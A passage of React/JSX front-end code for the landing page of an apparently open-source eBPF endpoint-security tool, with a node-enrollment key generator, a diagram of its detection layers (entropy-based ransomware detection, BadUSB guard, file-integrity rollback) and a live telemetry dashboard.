              <div className="absolute top-[8px] bottom-[-16px] -left-[16px] w-[16px] bg-gradient-to-b from-[#f8fafc] via-[#f1f5f9] to-[#e2e8f0] border-y-2 border-l-2 border-slate-500 rounded-l-xl [transform:skewY(-45deg)] z-10" />

              {/* 3. CONNECTED BOTTOM 3D WALL (Whitish Gradient Shading) */}
              <div className="absolute -bottom-[16px] left-[-8px] right-[8px] h-[16px] bg-gradient-to-r from-[#f1f5f9] via-[#e2e8f0] to-[#cbd5e1] border-x-2 border-b-2 border-slate-500 rounded-b-xl [transform:skewX(-45deg)] z-10" />
            </button>
          </div>
        </div>
      </section>

      {/* -------------------------------------------------------------------- */}
      {/* 🛡️ 2. FLEET NODE ENROLLMENT & SENSOR IDENTITY REGISTRATION           */}
      {/* -------------------------------------------------------------------- */}
      <section id="enrollment" className="py-8 px-6 max-w-4xl mx-auto relative z-10">
        <div className={`p-8 sm:p-10 rounded-3xl border backdrop-blur-sm shadow-md space-y-6 relative overflow-hidden transition-all ${darkMode
            ? 'bg-slate-900/25 border-slate-800/60 shadow-slate-950/30'
            : 'bg-white/35 border-white/60 shadow-slate-200/40'
          }`}>
          <div className="absolute top-0 right-0 w-64 h-64 bg-cyan-400/10 rounded-full blur-3xl pointer-events-none" />

          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 relative z-10">
            <div className="space-y-1">
              <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-emerald-500/10 text-emerald-600 border border-emerald-500/30 text-xs font-bold font-mono">
                <CheckCircle2 className="w-3.5 h-3.5 text-emerald-600" /> // DISTRIBUTED SENSOR REGISTRATION
              </div>
              <h2 className={`text-2xl font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>Fleet Node Enrollment & Sensor Identity</h2>
              <p className={`text-xs font-semibold ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                Zero commercial paywalls. Cryptographically enroll distributed Linux sensor nodes into your cluster.
              </p>
            </div>

            <button
              onClick={handleGenerateKey}
              className="bg-slate-900 hover:bg-slate-800 text-white font-bold px-6 py-3.5 rounded-xl text-xs transition-all shadow-md flex items-center justify-center gap-2 whitespace-nowrap transform hover:-translate-y-0.5"
            >
              <Key className="w-4 h-4 text-cyan-400" /> Generate Node Sensor Key
            </button>
          </div>

          {/* Key Output Render */}
          {enrollStatus && (
            <p className={`text-xs font-mono ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>{enrollStatus}</p>
          )}
          {generatedKey && (
            <div className={`p-4 rounded-2xl border flex items-center justify-between gap-4 text-sm animate-fade-in shadow-inner ${darkMode
                ? 'bg-slate-950/60 border-slate-800'
                : 'bg-white/70 border-slate-200'
              }`}>
              <div>
                <span className={`text-xs font-mono font-bold block ${darkMode ? 'text-slate-400' : 'text-slate-500'}`}>ENROLLED SENSOR NODE KEY:</span>
                <span className="text-cyan-700 font-mono font-black text-base tracking-wider">{generatedKey}</span>
              </div>
              <button
                onClick={handleCopyKey}
                className={`px-4 py-2 rounded-xl text-xs font-mono font-bold transition-all shadow-sm flex items-center gap-1.5 ${darkMode
                    ? 'bg-slate-800 text-white hover:bg-slate-700'
                    : 'bg-white border border-slate-300 text-slate-900 hover:bg-slate-50'
                  }`}
              >
                {copiedKey ? <CheckCircle2 className="w-3.5 h-3.5 text-emerald-600" /> : <Copy className="w-3.5 h-3.5 text-cyan-600" />}
                {copiedKey ? 'COPIED!' : 'COPY NODE KEY'}
              </button>
            </div>
          )}
        </div>
      </section>

      {/* -------------------------------------------------------------------- */}
      {/* 🛡️ 3. CROWDSTRIKE-STYLE CONCENTRIC EBPF ARCHITECTURE WHEEL (WIDE)      */}
      {/* -------------------------------------------------------------------- */}
      <section className="py-12 px-4 sm:px-8 max-w-7xl mx-auto relative z-10">
        <div className="w-full flex flex-col items-center justify-center space-y-10">

          {/* Section Header (Ultrawide Header - Single Line Layout) */}
          <div className="text-center space-y-3 max-w-5xl mx-auto">
            <div className="inline-flex items-center gap-2 px-4 py-1.5 rounded-full bg-cyan-500/10 text-cyan-800 border border-cyan-500/40 text-xs font-black font-mono shadow-xs tracking-wider">
              <Layers className="w-4 h-4 text-cyan-600 animate-pulse" /> // EBPF CONCENTRIC SECURITY ARCHITECTURE
            </div>
            <h2 className={`text-3xl sm:text-4xl md:text-5xl font-black tracking-tight whitespace-nowrap ${darkMode ? 'text-white' : 'text-slate-950'}`}>
              Unified eBPF Security Architecture
            </h2>
            <p className={`text-xs sm:text-sm md:text-base font-bold max-w-none whitespace-nowrap ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
              Linux Tracepoints, Entropy Heuristics &amp; Windows User-Mode BadUSB Protection.
            </p>
          </div>

          {/* Radial Arc Wheel Canvas & Nodes Container (Ultrawide Widescreen & No Top Clipping) */}
          <div className="relative w-full flex flex-col items-center justify-center pt-8 overflow-visible">

            {/* Ambient Background Radial Aura */}
            <div className={`absolute top-1/2 left-1/2 transform -translate-x-1/2 -translate-y-1/2 w-[48rem] h-[48rem] rounded-full blur-3xl opacity-35 transition-all duration-700 pointer-events-none ${activeArcNode <= 1 ? 'bg-cyan-500/40' :
                activeArcNode <= 4 ? 'bg-rose-500/40' : 'bg-purple-500/40'
              }`} />

            {/* SVG Ultrawide Concentric Arcs Wheel (Zero Clipping) */}
            <div className="relative w-full max-w-6xl aspect-[2.1/1] flex items-end justify-center overflow-visible">
              <svg className="w-full h-full drop-shadow-2xl overflow-visible" viewBox="0 0 1200 640" fill="none">
                <defs>
                  {/* Color Science Gradients */}
                  <radialGradient id="coreHubGrad" cx="50%" cy="100%" r="100%">
                    <stop offset="0%" stopColor="#0284c7" stopOpacity="1" />
                    <stop offset="50%" stopColor="#0f172a" stopOpacity="0.98" />
                    <stop offset="100%" stopColor="#020617" stopOpacity="1" />
                  </radialGradient>

                  <linearGradient id="arc1Grad" x1="0%" y1="0%" x2="100%" y2="0%">
                    <stop offset="0%" stopColor="#0284c7" />
                    <stop offset="50%" stopColor="#38bdf8" />
                    <stop offset="100%" stopColor="#0284c7" />
                  </linearGradient>

                  <linearGradient id="arc2Grad" x1="0%" y1="0%" x2="100%" y2="0%">
                    <stop offset="0%" stopColor="#e11d48" />
                    <stop offset="50%" stopColor="#f43f5e" />
                    <stop offset="100%" stopColor="#fb7185" />
                  </linearGradient>

                  <linearGradient id="arc3Grad" x1="0%" y1="0%" x2="100%" y2="0%">
                    <stop offset="0%" stopColor="#7c3aed" />
                    <stop offset="50%" stopColor="#a855f7" />
                    <stop offset="100%" stopColor="#c084fc" />
                  </linearGradient>

                  {/* SVG Neon Laser Glow Filters */}
                  <filter id="cyanLaserGlow" x="-30%" y="-30%" width="160%" height="160%">
                    <feGaussianBlur stdDeviation="8" result="blur1" />
                    <feGaussianBlur stdDeviation="3" result="blur2" />
                    <feMerge>
                      <feMergeNode in="blur1" />
                      <feMergeNode in="blur2" />
                      <feMergeNode in="SourceGraphic" />
                    </feMerge>
                  </filter>

                  <filter id="roseLaserGlow" x="-30%" y="-30%" width="160%" height="160%">
                    <feGaussianBlur stdDeviation="8" result="blur1" />
                    <feGaussianBlur stdDeviation="3" result="blur2" />
                    <feMerge>
                      <feMergeNode in="blur1" />
                      <feMergeNode in="blur2" />
                      <feMergeNode in="SourceGraphic" />
                    </feMerge>
                  </filter>

                  <filter id="purpleLaserGlow" x="-30%" y="-30%" width="160%" height="160%">
                    <feGaussianBlur stdDeviation="8" result="blur1" />
                    <feGaussianBlur stdDeviation="3" result="blur2" />
                    <feMerge>
                      <feMergeNode in="blur1" />
                      <feMergeNode in="blur2" />
                      <feMergeNode in="SourceGraphic" />
                    </feMerge>
                  </filter>

                  {/* Wide Arc Text Paths */}
                  <path id="textPathArc1" d="M 340 580 A 260 260 0 0 1 860 580" />
                  <path id="textPathArc2" d="M 240 580 A 360 360 0 0 1 960 580" />
                  <path id="textPathArc3" d="M 140 580 A 460 460 0 0 1 1060 580" />
                </defs>

                {/* ARC 3: OUTERMOST ENFORCEMENT & TELEMETRY ARC (Radius 460) */}
                <path
                  d="M 140 580 A 460 460 0 0 1 1060 580"
                  stroke={activeArcNode >= 5 ? 'url(#arc3Grad)' : darkMode ? '#334155' : '#cbd5e1'}
                  strokeWidth={activeArcNode >= 5 ? '14' : '6'}
                  strokeDasharray="12 10"
                  filter={activeArcNode >= 5 ? 'url(#purpleLaserGlow)' : undefined}
                  className="transition-all duration-500 cursor-pointer"
                  onMouseEnter={() => {
                    setActiveArcNode(5);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                />
                {/* Arc 3 Thick Invisible Hit Area for Smooth Mouse Hover */}
                <path
                  d="M 140 580 A 460 460 0 0 1 1060 580"
                  stroke="transparent"
                  strokeWidth="50"
                  fill="none"
                  className="cursor-pointer pointer-events-auto"
                  onMouseEnter={() => {
                    setActiveArcNode(5);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                />
                {/* Arc 3 Travelling Laser Beam Overlay */}
                {activeArcNode >= 5 && (
                  <path
                    d="M 140 580 A 460 460 0 0 1 1060 580"
                    stroke="#e9d5ff"
                    strokeWidth="8"
                    strokeLinecap="round"
                    filter="url(#purpleLaserGlow)"
                    className="animate-laser-beam pointer-events-none"
                  />
                )}
                <text
                  className="text-[12px] font-mono font-black uppercase tracking-[0.28em] cursor-pointer"
                  fill={darkMode ? '#f8fafc' : '#0f172a'}
                  onMouseEnter={() => {
                    setActiveArcNode(5);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                >
                  <textPath href="#textPathArc3" startOffset="50%" textAnchor="middle">
                    HUMAN & AUTOMATED ACTIVE ENFORCEMENT LAYER
                  </textPath>
                </text>

                {/* ARC 2: MIDDLE MATHEMATICAL DETECTION ARC (Radius 360) */}
                <path
                  d="M 240 580 A 360 360 0 0 1 960 580"
                  stroke={activeArcNode >= 2 && activeArcNode <= 4 ? 'url(#arc2Grad)' : darkMode ? '#334155' : '#cbd5e1'}
                  strokeWidth={activeArcNode >= 2 && activeArcNode <= 4 ? '14' : '6'}
                  strokeDasharray="10 8"
                  filter={activeArcNode >= 2 && activeArcNode <= 4 ? 'url(#roseLaserGlow)' : undefined}
                  className="transition-all duration-500 cursor-pointer"
                  onMouseEnter={() => {
                    setActiveArcNode(2);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                />
                {/* Arc 2 Thick Invisible Hit Area for Smooth Mouse Hover */}
                <path
                  d="M 240 580 A 360 360 0 0 1 960 580"
                  stroke="transparent"
                  strokeWidth="50"
                  fill="none"
                  className="cursor-pointer pointer-events-auto"
                  onMouseEnter={() => {
                    setActiveArcNode(2);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                />
                {/* Arc 2 Travelling Laser Beam Overlay */}
                {activeArcNode >= 2 && activeArcNode <= 4 && (
                  <path
                    d="M 240 580 A 360 360 0 0 1 960 580"
                    stroke="#fecdd3"
                    strokeWidth="8"
                    strokeLinecap="round"
                    filter="url(#roseLaserGlow)"
                    className="animate-laser-beam pointer-events-none"
                  />
                )}
                <text
                  className="text-[11px] font-mono font-black uppercase tracking-[0.22em] cursor-pointer"
                  fill={darkMode ? '#f8fafc' : '#0f172a'}
                  onMouseEnter={() => {
                    setActiveArcNode(2);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                >
                  <textPath href="#textPathArc2" startOffset="50%" textAnchor="middle">
                    REAL-TIME MATHEMATICAL & HARDWARE THREAT INTELLIGENCE
                  </textPath>
                </text>

                {/* ARC 1: INNER RING-0 KERNEL HOOKS ARC (Radius 260) */}
                <path
                  d="M 340 580 A 260 260 0 0 1 860 580"
                  stroke={activeArcNode <= 1 ? 'url(#arc1Grad)' : darkMode ? '#334155' : '#cbd5e1'}
                  strokeWidth={activeArcNode <= 1 ? '14' : '6'}
                  filter={activeArcNode <= 1 ? 'url(#cyanLaserGlow)' : undefined}
                  className="transition-all duration-500 cursor-pointer"
                  onMouseEnter={() => {
                    setActiveArcNode(0);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                />
                {/* Arc 1 Thick Invisible Hit Area for Smooth Mouse Hover */}
                <path
                  d="M 340 580 A 260 260 0 0 1 860 580"
                  stroke="transparent"
                  strokeWidth="50"
                  fill="none"
                  className="cursor-pointer pointer-events-auto"
                  onMouseEnter={() => {
                    setActiveArcNode(0);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                />
                {/* Arc 1 Travelling Laser Beam Overlay */}
                {activeArcNode <= 1 && (
                  <path
                    d="M 340 580 A 260 260 0 0 1 860 580"
                    stroke="#bae6fd"
                    strokeWidth="8"
                    strokeLinecap="round"
                    filter="url(#cyanLaserGlow)"
                    className="animate-laser-beam pointer-events-none"
                  />
                )}
                <text
                  className="text-[10px] font-mono font-black uppercase tracking-[0.2em] cursor-pointer"
                  fill={darkMode ? '#f8fafc' : '#0f172a'}
                  onMouseEnter={() => {
                    setActiveArcNode(0);
                    playMechanicalSwitchSound(soundEnabled, 'down');
                  }}
                >
                  <textPath href="#textPathArc1" startOffset="50%" textAnchor="middle">
                    RING 0 LINUX KERNEL BOUNDARY PROTECTOR
                  </textPath>
                </text>

                {/* CENTER NUCLEUS CORE HUB (Semi-Circle Dome) */}
                <path
                  d="M 440 580 A 160 160 0 0 1 760 580 Z"
                  fill="url(#coreHubGrad)"
                  stroke="#38bdf8"
                  strokeWidth="4"
                  className="drop-shadow-2xl"
                />

                {/* Core Nucleus Text Labels */}
                <g className="pointer-events-none text-center">
                  <circle cx="600" cy="485" r="32" fill="#0284c7" fillOpacity="0.25" stroke="#38bdf8" strokeWidth="2.5" />
                  <text x="600" y="492" textAnchor="middle" fill="#38bdf8" className="text-2xl font-black font-mono">
                    🛡️
                  </text>
                  <text x="600" y="538" textAnchor="middle" fill="#ffffff" className="text-lg font-black font-mono tracking-wider">
                    SINGLE SENSOR
                  </text>
                  <text x="600" y="562" textAnchor="middle" fill="#cbd5e1" className="text-[11px] font-black font-mono tracking-widest uppercase">
                    SINGLE DAEMON // REAL-TIME REACTIVE CONTAINMENT
                  </text>
                </g>
              </svg>

              {/* INTERACTIVE ULTRA-SMOOTH NODE BADGES PLACED ALONG WIDE ARCS */}
              <div className="absolute inset-0 pointer-events-none">
                {[
                  // Layer 1 Nodes (Inner Arc - Cyan)
                  { id: 0, label: 'sys_enter_execve', pos: 'bottom-[33%] left-[32%]', color: darkMode ? 'bg-slate-950/90 border-cyan-400 text-cyan-300' : 'bg-white/95 border-cyan-600 text-cyan-900 shadow-md', icon: Cpu },
                  { id: 1, label: 'BCC Runtime JIT Engine', pos: 'bottom-[33%] right-[32%]', color: darkMode ? 'bg-slate-950/90 border-cyan-400 text-cyan-300' : 'bg-white/95 border-cyan-600 text-cyan-900 shadow-md', icon: ShieldCheck },

                  // Layer 2 Nodes (Middle Arc - Crimson/Rose/Amber)
                  { id: 2, label: 'Shannon Entropy H(X)≥7.0', pos: 'bottom-[56%] left-[23%]', color: darkMode ? 'bg-slate-950/90 border-rose-400 text-rose-300' : 'bg-white/95 border-rose-600 text-rose-900 shadow-md', icon: Flame },
                  { id: 3, label: 'BadUSB HID Guard', pos: 'bottom-[75%] left-[45%]', color: darkMode ? 'bg-slate-950/90 border-amber-400 text-amber-300' : 'bg-white/95 border-amber-600 text-amber-900 shadow-md', icon: Zap },
                  { id: 4, label: 'SHA-256 FIM Rollback', pos: 'bottom-[56%] right-[23%]', color: darkMode ? 'bg-slate-950/90 border-emerald-400 text-emerald-300' : 'bg-white/95 border-emerald-600 text-emerald-900 shadow-md', icon: Lock },

                  // Layer 3 Nodes (Outer Arc - Purple/Indigo)
                  { id: 5, label: 'Reactive SIGKILL (9)', pos: 'bottom-[88%] left-[26%]', color: darkMode ? 'bg-slate-950/90 border-purple-400 text-purple-300' : 'bg-white/95 border-purple-600 text-purple-900 shadow-md', icon: Target },
                  { id: 6, label: 'Syslog & React Telemetry', pos: 'bottom-[88%] right-[26%]', color: darkMode ? 'bg-slate-950/90 border-indigo-400 text-indigo-300' : 'bg-white/95 border-indigo-600 text-indigo-900 shadow-md', icon: Activity }
                ].map((node) => {
                  const NodeIcon = node.icon;
                  const isActive = activeArcNode === node.id;
                  return (
                    <button
                      key={node.id}
                      onMouseEnter={() => { setActiveArcNode(node.id); playMechanicalSwitchSound(soundEnabled, 'down'); }}
                      onClick={() => setActiveArcNode(node.id)}
                      className={`pointer-events-auto absolute ${node.pos} transform -translate-x-1/2 translate-y-1/2 px-4 py-1.5 rounded-full border-2 text-[11px] font-mono font-black transition-all duration-300 flex items-center gap-2 ${node.color} ${isActive
                          ? 'scale-115 ring-4 ring-cyan-500/40 z-30 opacity-100 shadow-xl scale-110'
                          : 'opacity-90 hover:opacity-100 hover:scale-105 z-20'
                        }`}
                    >
                      <NodeIcon className="w-3.5 h-3.5" />
                      <span>{node.label}</span>
                    </button>
                  );
                })}
              </div>
            </div>

          </div>
        </div>
      </section>

      {/* -------------------------------------------------------------------- */}
      {/* 📡 4. SOFTWARE FEATURES: 3 SUBTLE LIGHT FROST CARDS                  */}
      {/* -------------------------------------------------------------------- */}
      <section id="features" className="py-12 px-6 max-w-5xl mx-auto relative z-10 space-y-10">
        <div className="text-center space-y-3">
          <div className="inline-flex items-center gap-2 text-cyan-700 text-xs font-bold font-mono">
            <Radio className="w-3.5 h-3.5 text-cyan-600 animate-pulse" /> // CORE SOFTWARE FEATURES
          </div>
          <h2 className={`text-3xl font-black ${darkMode ? 'text-white' : 'text-slate-950'}`}>Architected for Speed & Reliability</h2>
          <p className={`text-xs sm:text-sm font-semibold max-w-xl mx-auto ${darkMode ? 'text-slate-300' : 'text-slate-600'}`}>
            Combining eBPF kernel probes, Shannon entropy math, and immutable baseline hashing.
          </p>
        </div>

        {/* 3 Subtle Light Frost Cards with Eye-Zoom 3D Entrance */}
        <div className="grid grid-cols-1 md:grid-cols-3 gap-6 [perspective:1000px]">

          {/* Frosted Card 01 */}
          <div className={`animate-eye-zoom-4 p-6 rounded-2xl border backdrop-blur-sm shadow-sm transition-all duration-300 hover:-translate-y-1 space-y-3 ${darkMode
              ? 'bg-slate-900/25 border-slate-800/60 hover:border-cyan-500/40'
              : 'bg-white/35 border-white/60 hover:border-cyan-300 shadow-slate-200/30'
            }`}>
            <div className="w-11 h-11 rounded-2xl bg-cyan-50 border border-cyan-100 flex items-center justify-center text-cyan-700 font-bold">
              <Cpu className="w-6 h-6" />
            </div>
            <div className="text-[11px] font-mono font-bold text-cyan-700 bg-cyan-50/80 px-2 py-0.5 rounded border border-cyan-200 inline-block">
              [ FEATURE_01 // SYS_EXECVE ]
            </div>
            <h3 className={`text-base font-bold ${darkMode ? 'text-white' : 'text-slate-950'}`}>Linux Kernel Telemetry</h3>
            <p className={`text-xs leading-relaxed font-semibold ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
              Observes Linux syscalls asynchronously via eBPF tracepoints and enforces responses from userspace.
            </p>
          </div>

          {/* Frosted Card 02 */}
          <div className={`animate-eye-zoom-4 p-6 rounded-2xl border backdrop-blur-sm shadow-sm transition-all duration-300 hover:-translate-y-1 space-y-3 ${darkMode
              ? 'bg-slate-900/25 border-slate-800/60 hover:border-rose-500/40'
              : 'bg-white/35 border-white/60 hover:border-rose-300 shadow-slate-200/30'
            }`}>
            <div className="w-11 h-11 rounded-2xl bg-rose-50 border border-rose-100 flex items-center justify-center text-rose-700 font-bold">
              <Flame className="w-6 h-6" />
            </div>
            <div className="text-[11px] font-mono font-bold text-rose-700 bg-rose-50/80 px-2 py-0.5 rounded border border-rose-200 inline-block">
              [ FEATURE_02 // SHANNON_ENTROPY ]
            </div>
            <h3 className={`text-base font-bold ${darkMode ? 'text-white' : 'text-slate-950'}`}>Entropy Math Engine</h3>
            <p className={`text-xs leading-relaxed font-semibold ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
              Calculates mathematical write entropy ($H &gt; 7.0$) to catch zero-day ransomware bursts instantly.
            </p>
          </div>

          {/* Frosted Card 03 */}
          <div className={`animate-eye-zoom-4 p-6 rounded-2xl border backdrop-blur-sm shadow-sm transition-all duration-300 hover:-translate-y-1 space-y-3 ${darkMode
              ? 'bg-slate-900/25 border-slate-800/60 hover:border-indigo-500/40'
              : 'bg-white/35 border-white/60 hover:border-indigo-300 shadow-slate-200/30'
            }`}>
            <div className="w-11 h-11 rounded-2xl bg-indigo-50 border border-indigo-100 flex items-center justify-center text-indigo-700 font-bold">
              <Lock className="w-6 h-6" />
            </div>
            <div className="text-[11px] font-mono font-bold text-indigo-700 bg-indigo-50/80 px-2 py-0.5 rounded border border-indigo-200 inline-block">
              [ FEATURE_03 // FIM_ROLLBACK ]
            </div>
            <h3 className={`text-base font-bold ${darkMode ? 'text-white' : 'text-slate-950'}`}>FIM Auto-Rollback</h3>
            <p className={`text-xs leading-relaxed font-semibold ${darkMode ? 'text-slate-300' : 'text-slate-700'}`}>
              Monitors critical configuration file hashes and performs instant rollback if unauthorized changes occur.
            </p>
          </div>

        </div>
      </section>

      {/* -------------------------------------------------------------------- */}
      {/* 💻 4. EXECUTION PIPELINE COMMAND CONSOLE (LIGHT FROST CONSOLE)        */}
      {/* -------------------------------------------------------------------- */}
      <section id="pipeline" className="py-12 px-6 max-w-4xl mx-auto relative z-10">
        <div className={`p-6 sm:p-8 rounded-3xl border backdrop-blur-sm shadow-md relative overflow-hidden transition-all ${darkMode
            ? 'bg-slate-900/40 border-slate-800 shadow-slate-950/40'
            : 'bg-white/35 border-white/60 shadow-slate-200/40'
          }`}>

          {/* Header */}
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 pb-6 border-b border-slate-300/60">
            <div className="flex items-center gap-3">
              <div className="w-3 h-3 rounded-full bg-cyan-500 animate-ping" />
              <div>
                <span className={`text-sm font-extrabold tracking-wide block font-mono ${darkMode ? 'text-white' : 'text-slate-950'}`}>
                  [ PIPELINE COMMAND CONSOLE ]
                </span>
                <span className={`text-[11px] font-sans ${darkMode ? 'text-slate-400' : 'text-slate-500'}`}>
                  eBPF Intercept Channel 01
                </span>
              </div>
            </div>

            {/* Selector */}
            <div className={`flex items-center gap-1.5 p-1.5 rounded-2xl text-xs font-semibold border overflow-x-auto ${darkMode ? 'bg-slate-950/80 border-slate-800' : 'bg-white/80 border-slate-300'
              }`}>
              <button
                onClick={() => {
                  playMechanicalSwitchSound(!soundEnabled, 'down');
                  setActiveViewport('telemetry');
                }}
                className={`px-3.5 py-2 rounded-xl flex items-center gap-2 transition-all shrink-0 ${activeViewport === 'telemetry'
                    ? 'bg-cyan-600 text-white font-bold shadow-sm'
                    : darkMode ? 'text-slate-300 hover:text-white' : 'text-slate-700 hover:text-slate-950'
                  }`}
              >
                <Activity className="w-4 h-4" />
                <span>Live eBPF Feed</span>
                <span className={`w-2 h-2 rounded-full ${engineConnected ? 'bg-emerald-400 animate-ping' : 'bg-rose-400'}`} />
                {telemetryData.total_events > 0 && (
                  <span className="text-[10px] font-mono font-black px-1.5 py-0.5 rounded-full bg-black/25">
                    {telemetryData.total_events}
                  </span>
                )}
              </button>

              <button
                onClick={() => {
                  playMechanicalSwitchSound(!soundEnabled, 'down');
                  setActiveViewport('terminal');
                }}
                className={`px-3.5 py-2 rounded-xl flex items-center gap-2 transition-all shrink-0 ${activeViewport === 'terminal'
                    ? 'bg-cyan-600 text-white font-bold shadow-sm'
                    : darkMode ? 'text-slate-300 hover:text-white' : 'text-slate-700 hover:text-slate-950'
                  }`}
              >
                <Terminal className="w-4 h-4" /> Install Command
              </button>

              <button
                onClick={() => {
                  playMechanicalSwitchSound(!soundEnabled, 'down');
                  setActiveViewport('architecture');
                }}
                className={`px-3.5 py-2 rounded-xl flex items-center gap-2 transition-all shrink-0 ${activeViewport === 'architecture'
                    ? 'bg-purple-600 text-white font-bold shadow-sm'
                    : darkMode ? 'text-slate-300 hover:text-white' : 'text-slate-700 hover:text-slate-950'
                  }`}
              >
                <Layers className="w-4 h-4" /> Kernel Flow
              </button>

              <button
                onClick={() => {
                  playMechanicalSwitchSound(!soundEnabled, 'down');
                  setActiveViewport('simulator');
                }}
                className={`px-3.5 py-2 rounded-xl flex items-center gap-2 transition-all shrink-0 ${activeViewport === 'simulator'
                    ? 'bg-emerald-600 text-white font-bold shadow-sm'
                    : darkMode ? 'text-slate-300 hover:text-white' : 'text-slate-700 hover:text-slate-950'
                  }`}
              >
                <Play className="w-4 h-4" /> Attack Simulator
              </button>
            </div>
          </div>

          {/* VIEWPORT 0: REAL-TIME eBPF TELEMETRY FEED (ZERO MOCK) */}
          {activeViewport === 'telemetry' && (
            <div className="pt-6 space-y-5 text-xs font-sans relative z-10 animate-fade-in">
              {/* Top Engine Connection & Host Info Bar */}
              <div className={`p-4 rounded-2xl border flex flex-col md:flex-row md:items-center justify-between gap-3 ${engineConnected
                  ? darkMode ? 'bg-emerald-950/20 border-emerald-500/30' : 'bg-emerald-50/60 border-emerald-200'
                  : darkMode ? 'bg-rose-950/20 border-rose-500/30' : 'bg-rose-50/60 border-rose-200'
                }`}>
                <div className="flex items-center gap-3">
                  <div className={`w-3 h-3 rounded-full shrink-0 ${engineConnected ? 'bg-emerald-500 animate-pulse' : 'bg-rose-500'}`} />
                  <div>
                    <div className="flex items-center gap-2">
                      <span className={`font-mono font-black text-xs ${engineConnected ? 'text-emerald-600 dark:text-emerald-400' : 'text-rose-600 dark:text-rose-400'}`}>
                        {engineConnected ? '🟢 SPECTRE KERNEL ENGINE: ONLINE' : '🔴 SPECTRE KERNEL ENGINE: OFFLINE'}
                      </span>
                      <span className={`text-[10px] font-mono px-2 py-0.5 rounded-full border ${darkMode ? 'bg-slate-900 border-slate-700 text-slate-400' : 'bg-white border-slate-300 text-slate-600'
                        }`}>
                        PORT 5001
                      </span>
                    </div>
                    <div className={`text-[11px] font-mono mt-0.5 ${darkMode ? 'text-slate-400' : 'text-slate-600'}`}>
                      <span>Host: <strong className={darkMode ? 'text-white' : 'text-slate-900'}>{telemetryData.hostname}</strong></span>
                      <span className="mx-2">•</span>
                      <span>UUID: <code className="font-mono text-cyan-600 dark:text-cyan-400">{telemetryData.hardware_uuid}</code></span>
                    </div>
                  </div>
                </div>

                <div className="flex items-center gap-2 self-end md:self-auto">
                  <button
                    onClick={() => {
                      playMechanicalSwitchSound(!soundEnabled, 'down');
                      fetchTelemetry(true);
                    }}
                    disabled={isRefreshing}
                    className={`px-3 py-1.5 rounded-xl border font-mono text-[11px] font-bold flex items-center gap-1.5 transition-all shadow-xs ${darkMode
                        ? 'bg-slate-900 border-slate-700 text-slate-200 hover:bg-slate-800'
                        : 'bg-white border-slate-300 text-slate-800 hover:bg-slate-100'
                      }`}
                  >
                    <RefreshCw className={`w-3.5 h-3.5 ${isRefreshing ? 'animate-spin text-cyan-500' : 'text-slate-400'}`} />
                    <span>{isRefreshing ? 'Polling...' : 'Refresh Feed'}</span>
                  </button>
                </div>
              </div>

              {/* 4-Column Live Metric HUD */}
              <div className="grid grid-cols-2 lg:grid-cols-4 gap-3">
                <div className={`p-3.5 rounded-2xl border ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/70 border-slate-200'}`}>
                  <div className="flex items-center justify-between text-slate-500 text-[11px] font-mono font-bold">
                    <span>SYS_EXECVE / OPENAT</span>
                    <Activity className="w-3.5 h-3.5 text-cyan-500" />
                  </div>
                  <div className="text-xl font-black font-mono mt-1 text-cyan-600 dark:text-cyan-400">
                    {telemetryData.total_events}
                  </div>
                  <span className={`text-[10px] block mt-0.5 ${darkMode ? 'text-slate-400' : 'text-slate-500'}`}>
                    Real Kernel Syscalls
                  </span>
                </div>

                <div className={`p-3.5 rounded-2xl border ${telemetryData.total_threats > 0
                    ? darkMode ? 'bg-rose-950/30 border-rose-800/60' : 'bg-rose-50 border-rose-200'
                    : darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/70 border-slate-200'
                  }`}>
                  <div className="flex items-center justify-between text-slate-500 text-[11px] font-mono font-bold">
                    <span>NEUTRALIZED</span>
                    <ShieldAlert className={`w-3.5 h-3.5 ${telemetryData.total_threats > 0 ? 'text-rose-500 animate-pulse' : 'text-emerald-500'}`} />
                  </div>
                  <div className={`text-xl font-black font-mono mt-1 ${telemetryData.total_threats > 0 ? 'text-rose-600 dark:text-rose-400' : 'text-emerald-600 dark:text-emerald-400'}`}>
                    {telemetryData.total_threats}
                  </div>
                  <span className={`text-[10px] block mt-0.5 ${darkMode ? 'text-slate-400' : 'text-slate-500'}`}>
                    SIGKILL Terminations
                  </span>
                </div>

                <div className={`p-3.5 rounded-2xl border ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/70 border-slate-200'}`}>
                  <div className="flex items-center justify-between text-slate-500 text-[11px] font-mono font-bold">
                    <span>FIM AUTO-RESTORE</span>
                    <Lock className="w-3.5 h-3.5 text-indigo-500" />
                  </div>
                  <div className="text-xl font-black font-mono mt-1 text-indigo-600 dark:text-indigo-400">
                    {telemetryData.fim_violations.length}
                  </div>
                  <span className={`text-[10px] block mt-0.5 ${darkMode ? 'text-slate-400' : 'text-slate-500'}`}>
                    SHA-256 Tamper Reversals
                  </span>
                </div>

                <div className={`p-3.5 rounded-2xl border ${darkMode ? 'bg-slate-950/60 border-slate-800' : 'bg-white/70 border-slate-200'}`}>
                  <div className="flex items-center justify-between text-slate-500 text-[11px] font-mono font-bold">
                    <span>SOAR FORENSICS</span>
                    <Target className="w-3.5 h-3.5 text-purple-500" />
                  </div>
                  <div className="text-xl font-black font-mono mt-1 text-purple-600 dark:text-purple-400">
                    {telemetryData.soar_reports.length}
                  </div>
                  <span className={`text-[10px] block mt-0.5 ${darkMode ? 'text-slate-400' : 'text-slate-500'}`}>
                    Active Defense Incidents
                  </span>
                </div>
              </div>

